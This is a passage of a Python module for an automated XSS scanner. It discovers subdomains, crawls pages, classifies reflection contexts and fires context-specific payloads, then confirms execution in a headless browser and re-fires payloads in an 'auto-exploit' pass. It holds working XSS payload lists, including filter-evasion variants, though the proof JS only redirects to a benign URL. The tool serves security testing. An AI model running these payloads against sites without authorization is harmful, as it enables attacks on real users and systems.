"""
XSS Hunter — BugHunter AI Smart XSS Detection Bot (v2.1 module)
Authorized-internal-use XSS hunting engine:

    1. Subdomain discovery   (DNS brute + crt.sh CT logs, scope-locked)
    2. Live-host probing     (HTTP/HTTPS banner, title, redirect tracking)
    3. Page crawling         (BFS, same-registrable-domain only, links + forms)
    4. Injection discovery   (URL params + form fields, canary reflection + context)
    5. Context-aware XSS     (body / attribute / JS-string / textarea / title payloads)
    6. Execution proof       (optional headless-browser check: JS redirect to the
                              configured proof URL — default https://www.google.com,
                              any http(s) URL via cfg["proof_url"]; when
                              allow_interaction=True, simulates up to 3 Tab
                              keystrokes only after initial load and flags
                              interaction_used=True separately while reserving
                              CRITICAL severity for zero-interaction auto-fire;
                              no exfiltration, no destructive JS)
    7. Reporting             (JSON / Markdown / standalone CSP-hardened HTML)

Safety model (authorized internal assessments ONLY):
- Scope lock: every request host must equal the target host or be a subdomain of
  the target's registrable domain. Out-of-scope URLs are never requested.
- Benign payloads only: unique canary markers + a location redirect to the
  configured execution-proof URL as the proof. Nothing is exfiltrated.
- Polite pacing (configurable delay), bounded pages/params/payloads, stop_flag.
- HTML evidence is stored for every finding; report output is HTML-escaped and
  delivered with script-src 'none'.
"""

from __future__ import annotations

import concurrent.futures
import inspect
import ipaddress
import json
import logging
import os
import random
import re
import socket
import string
import time
from datetime import datetime
from urllib.parse import parse_qsl, urlencode, urljoin, urlparse, urlsplit, urlunparse, urlunsplit

import requests
from bs4 import BeautifulSoup

from modules.recon.recon import (
    enumerate_subdomains_crtsh,
    enumerate_subdomains_dns,
    get_headers,
)

GOOGLE_PROOF_URL = "https://www.google.com"  # default execution-proof target
DEFAULT_PROOF_URL = GOOGLE_PROOF_URL
JS_EXEC = "location='https://www.google.com'"  # default proof JS
logger = logging.getLogger("bughunter.xss_hunter")


def normalize_proof_url(raw: str) -> tuple[str, str]:
    """Validate a user-supplied execution-proof URL.

    Returns (proof_url, js_exec) where js_exec is the location-redirect
    JavaScript embedded into payloads. Raises ValueError when the URL is
    unusable: wrong scheme, missing host, or characters that would break
    the single-quoted payload strings.
    """
    url = (raw or "").strip()
    low_url = url.lower()
    if (
        not url
        or any(ord(ch) < 32 or ord(ch) == 127 for ch in url)
        or "%0d" in low_url
        or "%0a" in low_url
        or "%00" in low_url
        or any(ch in url for ch in ("'", '"', "\\", ";", "<", ">"))
    ):
        raise ValueError(f"unsafe characters in proof URL: {raw!r}")
    parsed = urlparse(url)
    if parsed.scheme not in ("http", "https") or not parsed.hostname:
        raise ValueError(f"invalid proof URL: {raw!r}")
    try:
        port_val = parsed.port
    except ValueError as exc:
        raise ValueError(f"invalid port in proof URL: {raw!r}") from exc
    if port_val is not None and not (1 <= port_val <= 65535):
        raise ValueError(f"invalid port in proof URL: {raw!r}")
    return url, f"location='{url}'"


def build_exploit_marker() -> str:
    """Unique per-finding exploit marker for the auto-exploit pass (CRITICAL only)."""
    return "bhx" + "".join(random.choices(string.ascii_lowercase + string.digits, k=10))


def mark_proof_url(proof_url: str, marker: str) -> str:
    """Append the exploit marker to the proof URL as `bh=<marker>`.

    The marker travels with the redirect, so a single visit of the marked
    PoC is attributable in two places at once: the target's request logs
    carry the injection request, and the proof landing URL carries the
    same unique marker.
    """
    sep = "&" if "?" in proof_url else "?"
    return f"{proof_url}{sep}bh={marker}"


DEFAULT_UA = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/126.0 Safari/537.36"
)

# Multi-label public suffixes handled by the simple registrable-domain heuristic
_MULTI_PART_SUFFIXES = {
    "co.uk", "org.uk", "ac.uk", "gov.uk",
    "com.eg", "org.eg", "net.eg", "edu.eg", "gov.eg", "mil.eg",
    "com.sa", "net.sa", "org.sa", "edu.sa", "gov.sa",
    "com.ae", "net.ae", "org.ae", "gov.ae", "ac.ae",
    "co.ke", "com.br", "com.au", "co.za", "com.tr",
}

_XSS_WORDLIST = [
    "www", "mail", "remote", "blog", "webmail", "server", "ns1", "ns2",
    "smtp", "secure", "vpn", "m", "shop", "ftp", "mail2", "test",
    "portal", "ns", "vpn2", "dev", "staging", "api", "app", "intranet",
    "cms", "admin", "intra", "git", "jenkins", "ci", "grafana", "kibana",
    "jira", "confluence", "wiki", "support", "helpdesk", "crm", "erp",
    "oa", "sso", "id", "auth", "login", "static", "cdn", "assets",
    "img", "images", "files", "download", "docs", "old", "new",
    "beta", "demo", "uat", "qa", "preprod", "prod", "backup", "db",
]

_DEFAULT_PAYLOADS = [
    # body / tag-breakout (auto-fire)
    "<svg onload={JS}>",
    "<img src=x onerror={JS}>",
    "<script>{JS}</script>",
    # filter-evasion basics
    "<sVg oNlOad={JS}>",
    "<<svg onload={JS}>",
]

_ATTR_PAYLOADS = [ #KEEP
    '" autofocus onfocus={JS} x="',
    '"><svg onload={JS}>',
    "' autofocus onfocus={JS} x='",
]

_JS_STRING_PAYLOADS = [
    "';{JS}//",
    '";{JS}//',
    "</script><svg onload={JS}>",
]

_JS_TEMPLATE_PAYLOADS = [
    "${{JS}}",
    "`;{JS}//",
    "</script><svg onload={JS}>",
]

_HTML_COMMENT_PAYLOADS = [
    "--><svg onload={JS}>",
    "--><img src=x onerror={JS}>",
]

_ATTR_EVENT_PAYLOADS = [
    ";{JS}//",
    "';{JS}//",
    '";{JS}//',
]

_BLOCK_PAYLOADS = {
    "textarea": ["</textarea><svg onload={JS}>"],
    "title": ["</title><svg onload={JS}>"],
}

_INTERACTION_PAYLOADS = [
    '" onmouseover={JS} x="',
]

_URL_ATTR_PREFIX_RE = re.compile(
    r"\b(?:href|src|action|formaction|data)\s*=\s*['\"]?$", re.I
)
_EVENT_ATTR_PREFIX_RE = re.compile(
    r"\bon[a-z]+\s*=\s*(?:\"[^\"]*|'[^']*|[^\s'\"]*)$", re.I
)
_DOM_SOURCE_RE = re.compile(
    r"\b(?:location\.(?:search|hash|href|pathname)|document\.(?:URL|documentURI|referrer)|"
    r"window\.name|URLSearchParams|(?:local|session)Storage\.getItem|event\.data)\b"
)
_DOM_SINK_RE = re.compile(
    r"(?:\.(?:innerHTML|outerHTML|srcdoc)\s*=|\bdocument\.(?:write|writeln)\s*\(|"
    r"\binsertAdjacentHTML\s*\(|\beval\s*\(|\bnew\s+Function\s*\(|"
    r"\b(?:setTimeout|setInterval)\s*\(|\blocation\.(?:href\s*=|(?:assign|replace)\s*\()|"
    r"\bcreateContextualFragment\s*\(|\$\([^)]*\)\.html\s*\()"
)
_JSONP_BYPASS_CDNS = (
    "ajax.googleapis.com",
    "cdnjs.cloudflare.com",
    "unpkg.com",
    "cdn.jsdelivr.net",
)


def evaluate_csp_xss_protection(headers: dict[str, str] | None) -> dict:
    """Assess whether HTTP Content-Security-Policy weakens or mitigates inline XSS execution."""
    hdrs = {str(k).lower(): str(v) for k, v in (headers or {}).items()}
    csp = hdrs.get("content-security-policy", "").strip()
    if not csp:
        return {
            "present": False,
            "bypassable": True,
            "reasons": ["missing-csp"],
            "summary": "No CSP header (inline script unmitigated)",
        }

    directives: dict[str, str] = {}
    for raw_part in csp.split(";"):
        part = raw_part.strip()
        if not part:
            continue
        tokens = part.split(None, 1)
        directives[tokens[0].lower()] = tokens[1] if len(tokens) > 1 else ""

    script_policy = directives.get("script-src") or directives.get("default-src") or ""
    low = script_policy.lower()
    reasons: list[str] = []
    if not script_policy:
        reasons.append("missing-script-src")
    if "'unsafe-inline'" in low and "'nonce-" not in low and "'strict-dynamic'" not in low:
        reasons.append("unsafe-inline")
    if "'unsafe-eval'" in low:
        reasons.append("unsafe-eval")
    if re.search(r"(?:^|\s)\*(?:\s|$)", low):
        reasons.append("wildcard-source")
    if re.search(r"(?:^|\s)data:(?:\s|$)", low):
        reasons.append("data-uri")
    for cdn in _JSONP_BYPASS_CDNS:
        if cdn in low:
            reasons.append(f"cdn-gadget:{cdn}")

    bypassable = bool(reasons)
    summary = (
        f"CSP weakens inline mitigation ({', '.join(reasons)})"
        if bypassable
        else "CSP enforces strict script-src (nonce/strict-dynamic/self)"
    )
    return {"present": True, "bypassable": bypassable, "reasons": reasons, "summary": summary}


def _build_canary_probe(marker: str) -> str:
    """Build a canary string where every dangerous delimiter follows `marker` independently."""
    return f"{marker}'{marker}\"{marker}<{marker}/{marker}({marker}){marker}`{marker}$"


def _replace_query_param(params: list[tuple[str, str]], target_name: str, new_val: str) -> str:
    """Encode query parameters preserving sibling params while replacing only `target_name`."""
    updated = [(k, new_val if k == target_name else v) for k, v in params]
    return urlencode(updated)


def _build_url_with_query(base: str, qs: str) -> str:
    """Safely attach an encoded query string without producing double-'?' URLs."""
    parsed = urlsplit(base)
    clean_base = urlunsplit((parsed.scheme, parsed.netloc, parsed.path, "", ""))
    return f"{clean_base}?{qs}" if qs else clean_base


def detect_dom_xss_sinks(html: str) -> list[dict]:
    """Passively detect script blocks containing both an untrusted DOM source and an unsafe sink."""
    hits: list[dict] = []
    for m in _SCRIPT_RE.finditer(html or ""):
        script_body = m.group(1) or ""
        src_m = _DOM_SOURCE_RE.search(script_body)
        sink_m = _DOM_SINK_RE.search(script_body)
        if src_m and sink_m:
            hits.append({
                "source": src_m.group(0),
                "sink": sink_m.group(0).rstrip("(=").strip(),
                "snippet": script_body.strip()[:160],
            })
    return hits


# ── Helpers ────────────────────────────────────────────────────────────────────

def _rand_marker(n: int = 8) -> str:
    return "bx" + "".join(random.choices(string.ascii_lowercase + string.digits, k=n))


def registrable_domain(host: str) -> str:
    """Very small registrable-domain heuristic (handles common multi-label TLDs)."""
    host = (host or "").lower().strip(".")
    if _is_ip(host):
        return host
    parts = host.split(".")
    if len(parts) >= 3 and ".".join(parts[-2:]) in _MULTI_PART_SUFFIXES:
        return ".".join(parts[-3:])
    return ".".join(parts[-2:]) if len(parts) >= 2 else host


def _is_ip(host: str) -> bool:
    try:
        ipaddress.ip_address(host.strip("[]"))
        return True
    except ValueError:
        return False


class _Scope:
    """Scope lock: only hosts inside the target's registrable domain (or exact IP)."""

    def __init__(self, hostname: str):
        self.root = registrable_domain(hostname)
        self.exact = {hostname.lower()}
        self.denied_log = set()

    def allows(self, url: str) -> bool:
        try:
            host = (urlparse(url).hostname or "").lower()
        except ValueError:
            return False
        if not host:
            return False
        if _is_ip(host) or ":" in host:
            return host in self.exact
        return host == self.root or host.endswith("." + self.root)

    def deny_note(self, url: str) -> str | None:
        if self.allows(url):
            return None
        host = urlparse(url).hostname or url
        if host not in self.denied_log:
            self.denied_log.add(host)
            return host
        return None


# ── Reflection context analysis ───────────────────────────────────────────────

_SCRIPT_RE = re.compile(r"<script\b[^>]*>(.*?)</script>", re.S | re.I)
_TA_RE = re.compile(r"<textarea\b[^>]*>(.*?)</textarea>", re.S | re.I)
_TITLE_RE = re.compile(r"<title\b[^>]*>(.*?)</title>", re.S | re.I)
_HTML_COMMENT_RE = re.compile(r"<!--(.*?)-->", re.S)


def find_contexts(html: str, marker: str) -> list[dict]:
    """Locate every occurrence of `marker` in the HTML and classify its context."""
    contexts = []
    for m in re.finditer(re.escape(marker), html):
        pos = m.start()
        # 1. Inside <script>…</script> (distinguish template literal vs quoted JS string)
        for sc in _SCRIPT_RE.finditer(html):
            if sc.start(1) <= pos <= sc.end(1):
                before_in_script = html[sc.start(1):pos]
                unescaped_bt = len(re.findall(r"(?<!\\)`", before_in_script))
                ctx_name = "js_template" if (unescaped_bt % 2 == 1) else "js_string"
                contexts.append({"context": ctx_name, "pos": pos})
                break
        else:
            # 2. Inside HTML comment <!-- ... -->
            if any(hc.start(1) <= pos <= hc.end(1) for hc in _HTML_COMMENT_RE.finditer(html)):
                contexts.append({"context": "html_comment", "pos": pos})
                continue
            # 3. Inside <textarea> / <title>
            if any(
                ta.start(1) <= pos <= ta.end(1) for ta in _TA_RE.finditer(html)
            ):
                contexts.append({"context": "textarea", "pos": pos})
                continue
            if any(
                ti.start(1) <= pos <= ti.end(1) for ti in _TITLE_RE.finditer(html)
            ):
                contexts.append({"context": "title", "pos": pos})
                continue
            # 4. Inside a tag (URL attr / inline event attr / quoted or unquoted attribute)
            lt = html.rfind("<", 0, pos)
            gt = html.rfind(">", 0, pos)
            if lt != -1 and gt < lt:  # we are inside a tag
                seg = html[lt:pos]
                dq = seg.count('"')
                sq = seg.count("'")
                if _URL_ATTR_PREFIX_RE.search(seg):
                    ctx = "attr_url"
                elif _EVENT_ATTR_PREFIX_RE.search(seg):
                    ctx = "attr_event"
                elif dq % 2 == 1:
                    ctx = "attr_dq"
                elif sq % 2 == 1:
                    ctx = "attr_sq"
                else:
                    ctx = "attr_unquoted"
                contexts.append({"context": ctx, "pos": pos})
            else:
                contexts.append({"context": "body", "pos": pos})
    return contexts


def _raw_reflection_check(resp_text: str, marker: str) -> dict:
    """Check independent survival of each dangerous delimiter adjacent to `marker`."""
    probe = _build_canary_probe(marker)
    return {
        "reflected": marker in resp_text,
        "raw_dq": f'{marker}"' in resp_text,
        "raw_sq": f"{marker}'" in resp_text,
        "raw_lt": f"{marker}<" in resp_text,
        "raw_slash": f"{marker}/" in resp_text,
        "raw_paren": f"({marker})" in resp_text,
        "raw_backtick": f"{marker}`" in resp_text,
        "raw_dollar": f"{marker}$" in resp_text,
        "probe": probe,
    }


def _pick_payloads(context: str, chars: dict, marker: str,
                   js_exec: str = JS_EXEC) -> list[tuple[str, str]]:
    """Return [(payload, context_label)] ordered by likelihood of auto-fire."""
    out: list[tuple[str, str]] = []
    if context in ("body", "tag_name"):
        for p in _DEFAULT_PAYLOADS:
            out.append((p.replace("{JS}", js_exec), "body"))
    elif context == "html_comment":
        for p in _HTML_COMMENT_PAYLOADS:
            out.append((p.replace("{JS}", js_exec), "html_comment"))
    elif context == "attr_url":
        out.append((f"javascript:{js_exec}", "url_attribute"))
        if chars.get("raw_dq"):
            for p in _ATTR_PAYLOADS[:2]:
                out.append((p.replace("{JS}", js_exec), "attribute"))
        if chars.get("raw_sq"):
            out.append((_ATTR_PAYLOADS[2].replace("{JS}", js_exec), "attribute"))
    elif context == "attr_event":
        for p in _ATTR_EVENT_PAYLOADS:
            out.append((p.replace("{JS}", js_exec), "attr_event"))
    elif context.startswith("attr"):
        prefer_sq = context == "attr_sq"
        if prefer_sq and chars.get("raw_sq"):
            out.append((_ATTR_PAYLOADS[2].replace("{JS}", js_exec), "attribute"))
        if chars.get("raw_dq"):
            for p in _ATTR_PAYLOADS[:2]:
                out.append((p.replace("{JS}", js_exec), "attribute"))
        if not prefer_sq and chars.get("raw_sq"):
            out.append((_ATTR_PAYLOADS[2].replace("{JS}", js_exec), "attribute"))
        if not out:
            # reflected inside attribute but quotes encoded — try interaction
            out.append((_INTERACTION_PAYLOADS[0].replace("{JS}", js_exec), "attribute-interaction"))
    elif context == "js_template":
        if chars.get("raw_dollar", True):
            out.append((_JS_TEMPLATE_PAYLOADS[0].replace("{JS}", js_exec), "js_template"))
        if chars.get("raw_backtick"):
            out.append((_JS_TEMPLATE_PAYLOADS[1].replace("{JS}", js_exec), "js_template"))
        out.append((_JS_TEMPLATE_PAYLOADS[2].replace("{JS}", js_exec), "js_breakout"))
    elif context == "js_string":
        if chars.get("raw_sq"):
            out.append((_JS_STRING_PAYLOADS[0].replace("{JS}", js_exec), "js_string"))
        if chars.get("raw_dq"):
            out.append((_JS_STRING_PAYLOADS[1].replace("{JS}", js_exec), "js_string"))
        out.append((_JS_STRING_PAYLOADS[2].replace("{JS}", js_exec), "js_breakout"))
    elif context == "textarea":
        for p in _BLOCK_PAYLOADS["textarea"]:
            out.append((p.replace("{JS}", js_exec), "textarea"))
    elif context == "title":
        for p in _BLOCK_PAYLOADS["title"]:
            out.append((p.replace("{JS}", js_exec), "title"))
    return out


def _collect_candidate_payloads(
    ctxs: list[dict],
    chars: dict,
    marker: str,
    js_exec: str,
    *,
    limit_contexts: int = 3,
) -> list[tuple[str, str]]:
    """Deduplicate multi-context payloads preserving priority order."""
    unique_ctxs = list(dict.fromkeys(c["context"] for c in ctxs))[:limit_contexts]
    candidates: list[tuple[str, str]] = []
    seen: set[str] = set()
    for ctx in unique_ctxs:
        for p_str, ctx_label in _pick_payloads(ctx, chars, marker, js_exec):
            if p_str not in seen:
                seen.add(p_str)
                candidates.append((p_str, ctx_label))
    return candidates


# ── Subdomain discovery ────────────────────────────────────────────────────────

def discover_subdomains(domain: str, wordlist: list[str] | None = None,
                        on_log=None) -> list[str]:
    """crt.sh CT logs + DNS brute with an internal wordlist. Scope-safe by design."""
    log = on_log or (lambda *a, **k: None)
    found: set[str] = set()

    # 1. crt.sh (external, passive)
    try:
        for rec in enumerate_subdomains_crtsh(domain):
            name = rec.get("subdomain", "")
            if name and name.endswith("." + registrable_domain(domain)):
                found.add(name.lower().strip("."))
        log(f"crt.sh: {len(found)} subdomain(s) so far", "info")
    except Exception as e:  # offline / blocked — non-fatal
        log(f"crt.sh unavailable: {e}", "muted")

    # 2. DNS brute
    words = wordlist or _XSS_WORDLIST
    root = registrable_domain(domain)
    try:
        for rec in enumerate_subdomains_dns(root, callback=None):
            found.add(rec["subdomain"].lower().strip("."))
    except Exception as e:
        log(f"DNS brute (built-in list) error: {e}", "muted")

    # extra brute with our wordlist (recon's list is small)
    import dns.resolver  # dnspython ships with the project
    resolver = dns.resolver.Resolver()
    resolver.lifetime = 1.5
    resolver.timeout = 1.5

    def _resolve(fqdn: str) -> str | None:
        try:
            resolver.resolve(fqdn, "A")
            return fqdn
        except Exception as exc:
            logger.debug("Subdomain DNS resolve skipped for %s: %s", fqdn, exc)
            return None

    with concurrent.futures.ThreadPoolExecutor(max_workers=12) as pool:
        for res in pool.map(_resolve, [f"{w}.{root}" for w in words]):
            if res:
                found.add(res)
                log(f"  DNS + {res}", "muted")

    return sorted(found)


# ── Live-host probing ─────────────────────────────────────────────────────────

def probe_host(host: str, timeout: float = 6.0, verify_ssl: bool = True,
               ua: str = DEFAULT_UA) -> dict | None:
    """Check http/https (host may include :port), return live info dict or None."""
    from modules.scanner.scanner import apply_roe_throttle, get_headers

    headers = get_headers()
    if ua:
        headers["User-Agent"] = ua
    for scheme in ("https", "http"):
        url = f"{scheme}://{host}"
        try:
            apply_roe_throttle()
            r = requests.get(url, headers=headers, timeout=timeout,
                             verify=verify_ssl, allow_redirects=True)
            title = ""
            soup = BeautifulSoup(r.text[:20000], "html.parser")
            if soup.title and soup.title.string:
                title = soup.title.string.strip()[:120]
            return {
                "host": host, "url": str(r.url), "status": r.status_code,
                "title": title, "server": r.headers.get("Server", ""),
                "len": len(r.content),
            }
        except requests.RequestException:
            continue
    return None


def probe_hosts(hosts: list[str], max_workers: int = 10, timeout: float = 6.0,
                verify_ssl: bool = True, ua: str = DEFAULT_UA,
                stop_flag=None, on_log=None) -> list[dict]:
    log = on_log or (lambda *a, **k: None)
    live: list[dict] = []

    def _one(h: str):
        if stop_flag is not None and stop_flag():
            return None
        info = probe_host(h, timeout=timeout, verify_ssl=verify_ssl, ua=ua)
        if info:
            log(f"  LIVE  {h}  [{info['status']}] {info['title'][:60]}", "success")
        return info

    with concurrent.futures.ThreadPoolExecutor(max_workers=max_workers) as pool:
        for res in pool.map(_one, hosts):
            if res:
                live.append(res)
    return live


# ── Crawler ────────────────────────────────────────────────────────────────────

class Crawler:
    """BFS crawler locked to the target scope. Collects pages, links, forms, param URLs."""

    def __init__(self, base_url: str, scope: _Scope, cfg: dict, stop_flag=None,
                 on_log=None):
        self.base = base_url.rstrip("/")
        self.scope = scope
        self.stop_flag = stop_flag or (lambda: False)
        self.on_log = on_log or (lambda *a, **k: None)
        self.max_pages = int(cfg.get("max_pages", 40))
        self.max_depth = int(cfg.get("max_depth", 3))
        self.delay = float(cfg.get("delay", 0.2))
        self.timeout = float(cfg.get("timeout", 10))
        self.verify_ssl = bool(cfg.get("verify_ssl", True))
        self.ua = cfg.get("user_agent", DEFAULT_UA)

        self.visited: set[str] = set()
        self.pages: list[dict] = []
        self.forms: list[dict] = []
        self.param_urls: list[str] = []
        self.dom_sinks: list[dict] = []

    def crawl(self) -> dict:
        from collections import deque

        queue: deque = deque([(self.base, 0)])
        while queue and len(self.visited) < self.max_pages:
            if self.stop_flag():
                break
            url, depth = queue.popleft()
            norm = url.split("#")[0].rstrip("/")
            if norm in self.visited or depth > self.max_depth:
                continue
            self.visited.add(norm)

            try:
                from modules.scanner.scanner import apply_roe_throttle, get_headers

                req_hdrs = get_headers()
                if self.ua:
                    req_hdrs["User-Agent"] = self.ua
                apply_roe_throttle()
                r = requests.get(url, headers=req_hdrs,
                                 timeout=self.timeout, verify=self.verify_ssl,
                                 allow_redirects=True)
            except requests.RequestException as e:
                self.on_log(f"  crawl miss {url[:70]} ({e.__class__.__name__})", "muted")
                continue

            final_host = urlparse(str(r.url)).hostname or ""
            if not self.scope.allows(str(r.url)):
                continue  # never follow out-of-scope redirects

            content_type = r.headers.get("Content-Type", "")
            page = {"url": str(r.url), "status": r.status_code,
                    "title": "", "depth": depth}
            if "text/html" not in content_type and not r.text[:200].lstrip().startswith("<"):
                self.pages.append(page)
                continue

            soup = BeautifulSoup(r.text[:300000], "html.parser")
            if soup.title and soup.title.string:
                page["title"] = soup.title.string.strip()[:120]
            self.pages.append(page)
            for hit in detect_dom_xss_sinks(r.text[:300000]):
                self.dom_sinks.append({"url": str(r.url), **hit})

            # links
            for a in soup.find_all("a", href=True):
                link = urljoin(str(r.url), a["href"]).split("#")[0]
                if not link.startswith(("http://", "https://")):
                    continue
                if not self.scope.allows(link):
                    d = self.scope.deny_note(link)
                    if d:
                        self.on_log(f"  [scope] skipped out-of-scope host: {d}", "muted")
                    continue
                if "?" in link and "=" in link:
                    self.param_urls.append(link)
                if link.rstrip("/") not in self.visited:
                    queue.append((link, depth + 1))

            # forms
            for form in soup.find_all("form"):
                action = urljoin(str(r.url), form.get("action") or str(r.url))
                inputs = []
                for inp in form.find_all(["input", "textarea", "select"]):
                    name = inp.get("name")
                    if name:
                        inputs.append({
                            "name": name,
                            "type": (inp.get("type") or inp.name or "").lower(),
                        })
                if inputs:
                    self.forms.append({
                        "page": str(r.url), "action": action,
                        "method": (form.get("method") or "get").lower(),
                        "inputs": inputs,
                    })
            time.sleep(self.delay)

        return {"pages": self.pages, "forms": self.forms,
                "param_urls": list(dict.fromkeys(self.param_urls)),
                "dom_sinks": self.dom_sinks}


# ── XSS tester ────────────────────────────────────────────────────────────────

class XSSFinder:
    def __init__(self, scope: _Scope, cfg: dict, stop_flag=None, on_log=None,
                 on_finding=None):
        self.scope = scope
        self.stop_flag = stop_flag or (lambda: False)
        self.on_log = on_log or (lambda *a, **k: None)
        self.on_finding = on_finding or (lambda *a: None)
        self.marker = _rand_marker()
        self.delay = float(cfg.get("delay", 0.2))
        self.timeout = float(cfg.get("timeout", 10))
        self.verify_ssl = bool(cfg.get("verify_ssl", True))
        self.ua = cfg.get("user_agent", DEFAULT_UA)
        self.max_payloads = int(cfg.get("max_payloads_per_param", 6))
        self.confirm = bool(cfg.get("confirm", True))
        # Auto-exploit: on every CRITICAL finding, re-fire the injection with a
        # unique marker appended to the proof redirect and verify the landing.
        self.auto_exploit = bool(cfg.get("auto_exploit", True))
        try:
            self.proof_url, self.js_exec = normalize_proof_url(
                str(cfg.get("proof_url") or GOOGLE_PROOF_URL)
            )
        except ValueError:
            self.proof_url, self.js_exec = GOOGLE_PROOF_URL, JS_EXEC
            self.on_log(
                f"invalid proof URL — falling back to {GOOGLE_PROOF_URL}", "warning"
            )
        self.proof_host = (urlparse(self.proof_url).hostname or "").lower()
        self.findings: list[dict] = []

    # ---- low-level ----
    def _build_req_headers(self) -> dict[str, str]:
        from modules.scanner.scanner import get_headers

        hdrs = get_headers()
        if self.ua:
            hdrs["User-Agent"] = self.ua
        return hdrs

    def _get(self, url: str) -> requests.Response | None:
        from modules.scanner.scanner import apply_roe_throttle

        try:
            apply_roe_throttle()
            return requests.get(url, headers=self._build_req_headers(),
                                timeout=self.timeout, verify=self.verify_ssl,
                                allow_redirects=False)
        except requests.RequestException:
            return None

    def _post(self, url: str, data: dict) -> requests.Response | None:
        from modules.scanner.scanner import apply_roe_throttle

        try:
            apply_roe_throttle()
            return requests.post(url, data=data, headers=self._build_req_headers(),
                                 timeout=self.timeout, verify=self.verify_ssl,
                                 allow_redirects=False)
        except requests.RequestException:
            return None

    def _add(self, **kw):
        f = {
            "vuln_type": kw.get("vuln_type", "Cross-Site Scripting (XSS)"),
            "severity": kw["severity"],
            "title": kw["title"],
            "description": kw["description"],
            "url": kw["url"],
            "parameter": kw.get("parameter", ""),
            "payload": kw.get("payload", ""),
            "evidence": kw.get("evidence", ""),
            "poc_url": kw.get("poc_url", ""),
            "confirmed": kw.get("confirmed", False),
            "context": kw.get("context", ""),
            "cvss": kw.get("cvss", 0.0),
            "found_at": datetime.now().isoformat(),
            "host": kw.get("host", ""),
        }
        if kw.get("exploit"):
            f["exploit"] = kw["exploit"]
        self.findings.append(f)
        self.on_finding(f)

    # ---- auto-exploit marker (fires on CRITICAL findings) ----
    def _fire_exploit_marker(self, base: str, params: list[tuple[str, str]],
                             pname: str, payload: str) -> dict | None:
        """Leave an attributable marker on a CRITICAL finding and verify it.

        Fires the same injection a second time with a UNIQUE marker appended
        to the proof redirect (`<proof_url>?bh=<marker>`):
          1. The target receives one more request whose log line carries the
             unique marker (the visit signature for the site owner).
          2. Every execution of the marked payload redirects the victim to
             the proof URL carrying the same marker.
          3. When a browser is available, the marked PoC is replayed headless
             to verify the markered redirect actually lands.
        Benign by design: the only JS is the location redirect itself.
        """
        if not payload or self.js_exec not in payload:
            return None
        marker = build_exploit_marker()
        marked_proof = mark_proof_url(self.proof_url, marker)
        marked_js = f"location='{marked_proof}'"
        marked_payload = payload.replace(self.js_exec, marked_js)
        marked_poc = _build_url_with_query(base, _replace_query_param(params, pname, marked_payload))

        r = self._get(marked_poc)
        time.sleep(self.delay)

        info: dict = {
            "marker": marker,
            "marked_proof_url": marked_proof,
            "poc_url": marked_poc,
            "http_status": getattr(r, "status_code", None),
            "fired": r is not None,
            "verified": False,
            "final_url": "",
            "fired_at": datetime.now().isoformat(),
        }
        if self.confirm:
            confirm_kwargs = {"proof_url": marked_proof}
            if "verify_ssl" in inspect.signature(browser_confirm_redirect).parameters:
                confirm_kwargs["verify_ssl"] = self.verify_ssl
            res = browser_confirm_redirect(marked_poc, **confirm_kwargs)
            info["verified"] = bool(res.get("confirmed"))
            info["final_url"] = str(res.get("final_url") or "")
            info["note"] = str(res.get("note") or "")
        self.on_log(
            f"[EXPLOIT] CRITICAL marker {marker} fired -> {marked_proof}"
            + ("  (browser verified)" if info["verified"] else ""),
            "success" if info["verified"] else "info",
        )
        return info

    # ---- parameter testing ----
    def test_param_url(self, url: str) -> int:
        """Test one parameterized URL. Returns number of findings added."""
        added = 0
        try:
            parsed = urlparse(url)
            base = urlunparse((parsed.scheme, parsed.netloc, parsed.path, "", "", ""))
            params = parse_qsl(parsed.query, keep_blank_values=True)
        except ValueError:
            return 0
        if not params:
            return 0

        for pname, original in params:
            if self.stop_flag():
                break
            added += self._test_param(base, pname, original, params=params)
        return added

    def _test_param(self, base: str, pname: str, original: str,
                    params: list[tuple[str, str]] | None = None) -> int:
        """GET-parameter XSS test preserving sibling query params and multi-context checks."""
        added = 0
        mk = self.marker
        base_params = params if params is not None else [(pname, original)]

        # 1. independent delimiter canary reflection
        canary = _build_canary_probe(mk)
        r = self._get(_build_url_with_query(base, _replace_query_param(base_params, pname, canary)))
        if r is None:
            return 0
        body = r.text
        chars = _raw_reflection_check(body, mk)
        if not chars["reflected"]:
            return 0

        ctxs = find_contexts(body, mk)
        if not ctxs:
            return 0
        # 2. multi-context payloads (up to 3 distinct reflection contexts on page)
        candidate_payloads = _collect_candidate_payloads(ctxs, chars, mk, self.js_exec)

        for payload, ctx_label in candidate_payloads[: self.max_payloads]:
            if self.stop_flag():
                break
            qs = _replace_query_param(base_params, pname, payload)
            poc_url = _build_url_with_query(base, qs)
            r2 = self._get(poc_url)
            time.sleep(self.delay)
            if r2 is None:
                continue
            exec_core = self.js_exec  # the JS that must survive unencoded
            if exec_core in r2.text:
                # payload landed raw with executing JS
                confirmed = False
                interaction_used = False
                confirm_note = ""
                if self.confirm:
                    confirm_kwargs = {"proof_url": self.proof_url}
                    if "verify_ssl" in inspect.signature(browser_confirm_redirect).parameters:
                        confirm_kwargs["verify_ssl"] = self.verify_ssl
                    res = browser_confirm_redirect(poc_url, **confirm_kwargs)
                    confirmed = bool(res.get("confirmed"))
                    interaction_used = bool(res.get("interaction_used"))
                    confirm_note = res.get("note", "")
                csp_info = evaluate_csp_xss_protection(getattr(r2, "headers", None))
                # CRITICAL only for auto-firing execution proof; a confirmation
                # that needed simulated interaction keeps the interaction-tier
                # severity (execution proven, but not hands-off).
                if confirmed and not interaction_used:
                    severity, cvss = "CRITICAL", 8.6
                elif "interaction" not in ctx_label:
                    severity, cvss = "HIGH", 7.1
                else:
                    severity, cvss = "MEDIUM", 4.5
                ev = (
                    f"Context: {ctx_label}. Payload reflected unencoded on "
                    f"{r2.status_code} response. Executing JS '{exec_core}' present "
                    f"in body ({len(r2.text)} bytes). CSP: {csp_info['summary']}. "
                    f"Browser proof: {confirm_note or ('confirmed' if confirmed else 'not run (playwright unavailable)')}"
                )
                # Auto-exploit: leave a unique, attributable marker on CRITICALs
                exploit_info = None
                if severity == "CRITICAL" and self.auto_exploit:
                    exploit_info = self._fire_exploit_marker(base, base_params, pname, payload)
                self._add(
                    severity=severity,
                    title=f"Reflected XSS in '{pname}' ({ctx_label})",
                    description=(
                        f"Parameter '{pname}' reflects attacker-controlled data into an "
                        f"HTML {ctx_label} context without encoding. The benign proof "
                        f"payload executes location redirect to {self.proof_url}."
                    ),
